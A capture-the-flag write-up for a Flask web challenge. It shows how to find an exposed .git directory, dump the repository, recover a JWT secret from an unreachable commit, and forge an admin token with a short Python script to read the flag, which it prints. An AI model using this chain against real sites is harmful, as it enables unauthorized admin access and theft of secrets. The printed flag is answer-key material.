# Web - Exposed .git

A Flask login/register app with a user dashboard and an admin page we can't reach. The flag lives on `/admin`, which needs `role: admin`. Goal is to get there.

## Finding the .git

First thing on any web box: poke for source control files that got deployed by accident. The usual suspect is an exposed `.git` folder.

Try the folder directly and it looks like a dead end:

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://TARGET:5000/.git/
# 400
```

Easy to write off as "nothing here" and move on. But the folder itself being blocked doesn't mean the files inside are. Ask for a specific file by its real path:

```bash
curl http://TARGET:5000/.git/HEAD
# ref: refs/heads/master
```

That's the giveaway. `/.git/` is refused, but `/.git/HEAD` hands you the file. The server is serving individual files and just doesn't do directory listings. Same trick works for the other known paths:

```bash
curl http://TARGET:5000/.git/config
# 200
```

So the whole repo is sitting there, we just have to request each object by name instead of browsing. A scanner like `dirsearch` or `nuclei` would flag `/.git/HEAD` the same way; the lesson is to check the known files, not just the folder, before deciding it's a dead end.

A tool that knows the git layout can walk those paths for us.

## Dumping it

`git-dumper` walks the refs, packs and logs and rebuilds the repo locally:

```bash
pip install git-dumper
git-dumper http://TARGET:5000/.git/ loot
cd loot
```

Now look at the history:

```bash
git log --oneline
```

```
cleanup before deploy
Finished all the requirements
user roles and admin panel
Roll back to prevent leaks
logout, auto-login after register, flag placeholder
login handling and basic dashboard
added user registration
added Login page
Initial structure
```

Notice "Roll back to prevent leaks". Someone undid something on purpose. That's a hint to look for commits that aren't on the branch anymore.

## Finding the hidden commit

`git log` only shows what's reachable from `master`. A rollback leaves the old commit dangling. Find dangling commits with fsck:

```bash
git fsck --unreachable --no-reflogs
```

```
unreachable commit 6caf08e...
```

Show it:

```bash
git show 6caf08e
```

```python
-JWT_SECRET = os.environ.get("JWT_SECRET")
+JWT_SECRET = "sup3r_s3cr3t_l3m0n_key_2026_1234321"
```

There's the JWT signing secret. It was hardcoded in one commit, then moved to `.env` and rolled off the branch, but the object is still in the dumped repo.

There are a few decoy `flag{...}` strings scattered in other commits (grep the history and you'll hit them). Those are fake. The real flag is never in git, only the secret is.

## Forging an admin token

The app signs session JWTs with that secret using HS256. With the secret, we mint our own token with `role: admin`:

```python
import jwt, datetime
secret = "sup3r_s3cr3t_l3m0n_key_2026_1234321"
token = jwt.encode({
    "sub": "admin",
    "role": "admin",
    "iat": datetime.datetime.utcnow(),
    "exp": datetime.datetime.utcnow() + datetime.timedelta(hours=1),
}, secret, algorithm="HS256")
print(token)
```

Set it as the `token` cookie and hit `/admin`:

```bash
curl http://TARGET:5000/admin --cookie "token=<token>"
```

The admin page renders the flag.

```
L3m0n{3b4eba365d8eb368d142b32eed3c4937}
```
